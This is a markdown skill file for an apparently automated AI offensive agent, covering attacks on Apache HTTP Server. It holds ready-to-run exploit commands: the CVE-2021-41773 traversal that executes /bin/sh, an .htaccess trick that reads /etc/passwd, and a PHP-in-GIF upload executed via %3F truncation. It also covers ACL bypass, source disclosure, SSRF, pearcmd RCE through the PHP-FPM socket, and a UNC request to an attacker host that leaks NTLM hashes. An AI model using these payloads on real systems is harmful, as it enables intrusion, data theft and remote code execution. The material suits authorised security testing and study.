---
name: apache
description: Apache HTTP Server (httpd). technology-agent is pointed here when recon fingerprints Apache. Covers info-leak handlers (server-status/info/balancer-manager), CVE-2021-41773 path traversal→RCE, .htaccess ErrorDocument LFI, Orange Tsai's Confusion Attacks (filename/handler/DocumentRoot, %3F truncation, local /usr/share gadgets → SSRF/RCE), and the version-gated 2.4.56–2.4.65 regressions.
---

# Apache HTTP Server (httpd)

Apache's power comes from stackable modules (mod_rewrite, mod_proxy, mod_cgi, mod_headers, PHP
handlers) that mutate the *same* request record in stages — so **semantic disagreement between
modules** ("Confusion Attacks") turns benign config into file read / source disclosure / SSRF / RCE.
**Version is everything here** — almost every primitive below is gated to a 2.4.x range, so fingerprint
the exact version first. Organized from HackTricks (Orange Tsai's research + recent CVEs).

> **Black-box first (this is a remote skill).** The info-leak handlers, CVE-2021-41773, and **all the
> Confusion Attacks** are exploited by sending **crafted URLs** — you never need to see the server's
> config; the config directives quoted below are only *what makes the target vulnerable*, you probe
> for the *behavior*. Two things need more than a URL: the config-audit greps
> (`scripts/config_audit.sh`) are **white-box** (config/source access, or use them *after* you land an
> LFI/RCE), and the `.htaccess` ErrorDocument LFI needs the **precondition** that you can
> control/upload a `.htaccess` (an upload feature / FTP), not full server access.

## Fingerprint / confirm + version

`Server:` response header, default error-page signatures, `/icons/` presence. Get the **exact 2.4.x**
— the confusion-attack hardening and the re-enable flags all pivot on it (2.4.49/50, 2.4.56, 2.4.60,
2.4.61, 2.4.62, 2.4.64, 2.4.65). If config/source is available (white-box), also read
`/etc/apache2/**` and `/usr/local/apache2/conf/**`.

## Attack surface

- **Built-in info-leak handlers** — `/server-status`, `/server-info`, `/balancer-manager` (below).
- **CGI** (`mod_cgi`, `/cgi-bin/`) — path traversal (CVE-2021-41773) and the handler-confusion
  local-redirect chains.
- **`.htaccess`** you can control/upload (with `AllowOverride FileInfo`) → `ErrorDocument`/`SetHandler`
  primitives.
- **`mod_rewrite` / `mod_proxy` configs** reflecting `$1`/`$2`/`%{HTTP:*}` into a backend URL or a
  filesystem path → request splitting, path escapes, handler selection.
- **PHP handler mappings** (`AddType`/`AddHandler`/`SetHandler`, PHP-FPM `?`-stripping).

## Info-leak handlers (check these first — quick black-box wins)

```bash
for u in /server-status /server-status?auto /server-info /server-info?config /server-info?list /balancer-manager; do
  echo "### $u"; curl -sk -i "https://target$u" | sed -n '1,40p'; done
```
- **`/server-status?auto`** (esp. `ExtendedStatus On`) — live requests, client IPs, vhosts, internal
  paths, admin URLs, tokens in request lines.
- **`/server-info?config`** — parsed config: `DocumentRoot`, `ProxyPass`, `ScriptAlias`, `SetHandler`,
  auth rules, backend hosts, modules. Grep it for pivots:
  `grep -E 'ProxyPass|ProxyPassMatch|SetHandler|AddHandler|AddType|ScriptAlias|ExecCGI|DAV On|AllowOverride'`.
  (Note: `server-info` doesn't list `.htaccess` directives — absence there isn't proof.)
- **`/balancer-manager`** — BalancerMember backends/routes; if writable, disable backends / change weights.

## Known weaknesses (version-gated)

- **CVE-2021-41773 / 42013 (2.4.49/2.4.50) — path traversal → LFI/RCE** (with `mod_cgi`):
  `curl 'http://t/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh' --data 'echo Content-Type: text/plain; echo; id'`.
- **`.htaccess` ErrorDocument LFI** (2.4, `ap_expr`, `AllowOverride FileInfo`) — if you control a dir's
  `.htaccess`: `ErrorDocument 404 %{file:/etc/passwd}` then request a missing path → reads any file
  the worker (www-data) can read. (If `.htaccess` is root-owned but the parent dir is tenant-writable,
  rename it and upload your own via SFTP.)
- **Confusion Attacks (Orange Tsai; ≤2.4.59, re-openable by the 2.4.60 flags):**
  - **Filename truncation / path truncation** — `mod_rewrite` trims after `?`; an encoded
    `%2F...%3F` escapes the intended path: `/user/orange%2Fsecret.yml%3F` → reads `secret.yml`.
  - **Mislead RewriteFlag** — a rule forcing `.php` execution + `?`: upload a GIF with PHP
    (`GIF89a <?=\`id\`;>`), then `curl /upload/1.gif%3fooo.php` → executes it.
  - **ACL bypass** — `<Files "admin.php">` auth is bypassed via `admin.php%3Fooo.php` (PHP-FPM strips
    after `?`).
  - **DocumentRoot confusion** — `RewriteRule ^/html/(.*)$ /$1.html` makes Apache test both DocumentRoot
    and filesystem root → `/etc/...` primitive.
  - **Source disclosure** — append `%3F`: `/cgi-bin/download.cgi%3F` leaks CGI source;
    `curl 'http://www.local/var/www.local/config.php%3F' -H 'Host: static.local'` leaks PHP source
    cross-vhost.
  - **Local `/usr/share` gadgets** (Debian/Ubuntu allow `Require all granted` there) — chain a
    file-read/handler primitive to info-disclosure (`dump-env.php`, nginx/jetty `web.xml`), XSS
    (LibreOffice help), LFI (`jpgraph`/`jquery-jfeed` `proxy.php`), SSRF (`magpie_debug.php`), RCE
    (PHPUnit/phpLiteAdmin); jailbreak allowed dirs via installed-software symlinks (cacti/solr/…).
  - **Handler Confusion** (`AddType`≈`AddHandler` legacy) — overwrite `r->handler` via a
    `Content-Type`-controlling chain to disclose PHP source, or **invoke an arbitrary handler** through
    a CGI **local-redirect** (needs CRLF injection in CGI headers or SSRF with full header control):
    reach `server-status`, or `Content-Type: proxy:` → **full SSRF** / `proxy:unix:/run/php/php-fpm.sock|fcgi://…`
    → PHP-FPM socket → **RCE via pearcmd** (`pearcmd.php` in the official PHP Docker image).
- **Recent version-gated notes** (fingerprint, then test):
  - **2.4.56** — reverse-proxy **request splitting** where `RewriteRule [P]` / `ProxyPassMatch`
    reflects captures into the proxied target → smuggling / ACL bypass / cache poisoning.
  - **2.4.60** — `UnsafeAllow3F` / `UnsafePrefixStat` re-enable the `%3F`-truncation and path-escape
    primitives; if present, re-test the confusion tricks.
  - **2.4.60–2.4.61** — `AddType application/x-httpd-php` regression discloses PHP **source** on
    indirect requests (fixed 2.4.62). Prefer `SetHandler` in configs; test indirect paths.
  - **2.4.64** — request-controlled `Content-Type` + `mod_headers` + `mod_proxy` → outbound proxy to
    attacker URLs; and the **`RewriteCond expr ...` bug** (all expr tests evaluate **true** — every
    expr-based IP/header/path gate is bypassed).
  - **Windows UNC / NTLM coercion** (≤2.4.65, esp. `AllowEncodedSlashes On` + `MergeSlashes Off`):
    `curl 'http://server/%5C%5Cattacker/path'` → outbound SMB → NTLM leak/relay (also via a `.var`
    type-map upload).

## Testing

Black-box: hit the info-leak handlers; version-fingerprint → try the CVE-2021-41773 traversal and the
`%3F` confusion tricks that match the version; probe `/usr/share/...` gadgets. White-box (config/source
available): run the audit greps in `scripts/config_audit.sh` (`ProxyPassMatch`, `UnsafeAllow3F`,
`RewriteCond expr`, `AddType ...x-httpd`, `.htaccess` control). Payloads in
`payloads/confusion_attacks.txt`; handler/gadget paths in `wordlists/`.

## False positives & impact

- A `%3F`/traversal that returns a normal 404/403 isn't vulnerable — you need the *disclosed source*,
  *file contents*, or *executed command* as proof. `server-info`/`server-status` may be intentionally
  `Require local` — reaching them cross-context is the finding.
- Impact ranges from **info disclosure** (config/status, source code) → **SSRF** (proxy handler, cloud
  metadata is blocked by an added `X-Forwarded-For`, but internal services aren't) → **NTLM
  theft/relay** (Windows) → **RCE** (CVE-2021-41773, pearcmd via PHP-FPM socket). Pin the exact
  version for any version-gated claim; keep RCE proof minimal.

---

Supporting files:
- `wordlists/handlers.txt` — info-leak handler URLs to probe
- `wordlists/local_gadgets.txt` — `/usr/share/...` gadget paths (Debian/Ubuntu)
- `payloads/confusion_attacks.txt` — CVE-2021-41773, `%3F` truncation/ACL-bypass/source-disclosure,
  handler-confusion CGI local-redirect chains (SSRF / PHP-FPM socket / pearcmd RCE)
- `scripts/config_audit.sh` — white-box config-audit greps (when config/source is available)

`technology-agent` reads this file first (recon fingerprints Apache → dispatch). Heavy fuzzing runs on the VPS.
